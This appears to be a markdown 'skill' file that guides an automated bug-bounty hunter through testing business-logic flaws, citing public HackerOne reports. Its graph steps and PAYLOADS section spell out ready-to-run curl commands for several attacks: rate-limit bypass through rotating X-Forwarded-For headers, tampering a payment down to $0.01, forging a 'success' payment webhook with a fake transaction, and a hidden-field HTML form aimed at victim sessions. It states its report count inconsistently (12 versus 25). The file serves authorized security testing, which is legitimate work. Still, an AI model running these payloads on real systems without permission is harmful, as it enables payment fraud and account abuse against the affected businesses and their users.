---
name: hunt-business-logic
description: Hunting skill for business logic vulnerabilities. Built from 12 public bug bounty reports. Covers coupon-race-stacking (Instacart, Stripe, Reverb), negative-quantity-in-cart price tampering (Upserve, Eternal/Zomato), decimal/fraction price-field overflow (Shipt), client-side checkout amount trust on PayPal redirect (WordPress.org), price-per-unit mass-assignment (Krisp), and archived-price swap / cart-TOCTOU (Stripe). Use when hunting business logic — heavy emphasis on financial-impact-demonstrated cases.
sources: hackerone_public, github
report_count: 25
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "URL patterns: /checkout, /order, /subscribe, /payment, /verify, /confirm, /callback, /internal, /employee, /admin, /api/v*/payment, /webhook"
  - "Header signals: Set-Cookie with unvalidated session state, payment provider names in responses, 200 OK on verification endpoints without CAPTCHA"
  - "JS patterns: hardcoded internal URLs, client-side price calculation, frontend-only verification logic, fetch API calls without anti-CSRF tokens"
  - "Tech stack: Shopify storefronts, IP-based rate limiting, payment webhooks without HMAC, SMS callback flows"
requires:
  - "target serves business logic endpoints handling financial transactions or state changes"
  - "target accepts client-supplied data for authorization or pricing decisions"
skip_if:
  - "target is static content only (no payment, order, or verification endpoints)"
  - "all sensitive operations require server-side validation with immutable pricing"
related_skills:
  hunt-race-condition: "business logic race conditions overlap with coupon/credit redemption"
  hunt-idor: "client-supplied identifiers in business flows"
  hunt-api-misconfig: "verification bypass and mass-assignment in APIs"
  hunt-ato: "business logic email/payment flows for account takeover"
  security-arsenal: "business logic probe checklist"
  triage-validation: "gate validation for business logic findings"

## GRAPH

### 1. DETECT_BUSINESS_LOGIC_SURFACE
type: probe
action: "Find business logic endpoints via crawling and JS analysis"
run: |
  curl -s "https://$TARGET/" | grep -oE '("/checkout"|/order|/payment|/subscribe|/verify")' || true
  curl -s "https://$TARGET/assets/app.js" | grep -oE '("/employee"|/internal|/admin")' || true
pass: "Found business logic endpoint" → 2. CHECK_AUTH
fail: "No business logic endpoints" → 8. NOT_VULNERABLE
note: "URL patterns and internal references indicate business logic surfaces"

### 2. CHECK_AUTH_BOUNDARIES
type: detect
action: "Determine if endpoint requires authentication"
run: |
  curl -sI "https://$TARGET/$ENDPOINT" -o /dev/null -w "%{http_code}"
  curl -s "https://$TARGET/$ENDPOINT" | grep -iE "login|signin|auth" || true
pass: "Unauthenticated or weakly authenticated endpoint" → 3. ENUMERATE_VERIFICATION
fail: "Strong server-side auth enforced" → 8. NOT_VULNERABLE
note: "Unauthenticated business logic surfaces are high-value targets"

### 3. ENUMERATE_VERIFICATION_FLOWS
type: probe
action: "Identify verification steps (email, phone, payment)"
run: |
  curl -s "https://$TARGET/api/v1/verify" || true
  curl -s "https://$TARGET/api/v1/confirm" || true
  curl -s -X POST "https://$TARGET/api/v1/enable" -H "Content-Type: application/json" -d '{}' -o /dev/null -w "%{http_code}"
pass: "Verification endpoints exist but bypassable" → 4. TEST_RATE_LIMIT
fail: "All verification enforced server-side" → 8. NOT_VULNERABLE
note: "Bypassable verification indicates business logic weakness"

### 4. TEST_RATE_LIMIT
type: exploit
action: "Bypass IP-based rate limiting via header rotation"
run: |
  for i in $(seq 1 50); do
    curl -s -X POST "https://$TARGET/api/v1/subscribe" \
      -H "X-Forwarded-For: 10.0.0.$i" \
      -H "X-Real-IP: 10.0.0.$i" \
      -H "Content-Type: application/json" \
      -d '{"email":"test'$i'@example.com"}' -o /dev/null -w "%{http_code}"
  done
pass: "Multiple subscriptions accepted" → 5. TEST_PAYMENT_TAMPER
fail: "Rate limiting enforced correctly" → 8. NOT_VULNERABLE
note: "Header rotation bypasses IP-based limits"

### 5. TEST_PAYMENT_TAMPER
type: exploit
action: "Tamper payment amount in transit"
run: |
  curl -s -X POST "https://$TARGET/api/v1/payment/initiate" \
    -H "Content-Type: application/json" \
    -d '{"amount":0.01,"currency":"USD","order_id":"12345"}' -o /dev/null -w "%{http_code}"
  curl -X POST "https://$TARGET/api/v1/webhook" \
    -H "Content-Type: application/json" \
    -d '{"status":"success","amount":0.01,"order_id":"12345","transaction_id":"fake"}'
pass: "Payment processed with tampered amount" → 6. BUILD_POC
fail: "Payment validation blocks tampering" → 8. NOT_VULNERABLE
note: "Test webhook validation and amount enforcement"

### 6. BUILD_POC
type: probe
action: "Demonstrate exploit with real browser using $SESSION_COOKIE"
run: |
  cat > /tmp/business_logic_poc.html << 'POCEOF'
  <!doctype html>
  <form action="https://$TARGET/api/v1/payment/initiate" method="POST">
    <input type="hidden" name="amount" value="0.01">
    <input type="hidden" name="currency" value="USD">
    <input type="hidden" name="order_id" value="12345">
    <input type="submit" value="Pay $0.01">
  </form>
  POCEOF
pass: "Exploit reproducible with $SESSION_COOKIE" → 7. WRITE_FINDING
fail: "Exploit not reproducible" → 8. NOT_VULNERABLE
note: "Open PoC in browser while logged in with $SESSION_COOKIE"

### 7. WRITE_FINDING
type: report
severity: High
title: "Business Logic Vulnerability — {endpoint} amount tampering / verification bypass"
evidence:
  - "Screenshot of payment tampering result"
  - "Request/response showing bypassed verification"
  - "Webhook acceptance of fake transaction"
note: "Severity: High for financial impact, Medium for verification bypass"

### 8. NOT_VULNERABLE
type: report
severity: none
action: "Target hardened against business logic abuse. Record and move on."

## PAYLOADS

- header-rotation: |
  for i in $(seq 1 100); do
    curl -s -X POST "https://$TARGET/api/subscribe" \
      -H "X-Forwarded-For: 10.0.0.$i" \
      -H "X-Real-IP: 10.0.0.$i" \
      -H "Content-Type: application/json" \
      -d '{"email":"victim'$i'@example.com"}' -o /dev/null -w "%{http_code}"
  done

- payment-tamper: |
  curl -s -X POST "https://$TARGET/api/payment/initiate" \
    -H "Content-Type: application/json" \
    -d '{"amount":0.01,"currency":"USD","order_id":"12345"}'

- internal-discovery: |
  curl -s "https://$TARGET/assets/app.js" | grep -oE '("/employee"|/internal|/admin")'

- verification-bypass: |
  curl -s -X POST "https://$TARGET/api/v1/enable" \
    -H "Cookie: session=$SESSION_COOKIE" \
    -H "Content-Type: application/json" \
    -d '{"email":"victim@example.com"}'

## VALIDATION

1. Exploit works with $SESSION_COOKIE on $TARGET/$ENDPOINT
2. Measurable financial impact or authorization bypass demonstrated (e.g., $0.01 payment processed)
3. Reproducible from scratch within 10 minutes using documented steps

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Payment amount tampering | hunt-race-condition | Financial loss via coupon/credit race |
| Verification step bypass | hunt-ato | Account takeover without email verification |
| Rate limit bypass via headers | hunt-api-misconfig | Abuse of subscription/API endpoints |
| Internal page access | hunt-idor | Unauthorized access to privileged endpoints |

## REFERENCES

- Stripe fee discount race redemption ([H1 #1849626](https://hackerone.com/reports/1849626))
- Reverb gift-card race multi-redemption ([H1 #759247](https://hackerone.com/reports/759247))
- Upserve negative-quantity price manipulation ([H1 #364843](https://hackerone.com/reports/364843))
- Krisp price-per-unit mass-assignment ([H1 #1446090](https://hackerone.com/reports/1446090))
- Stripe archived price swap ([H1 #1328278](https://hackerone.com/reports/1328278))
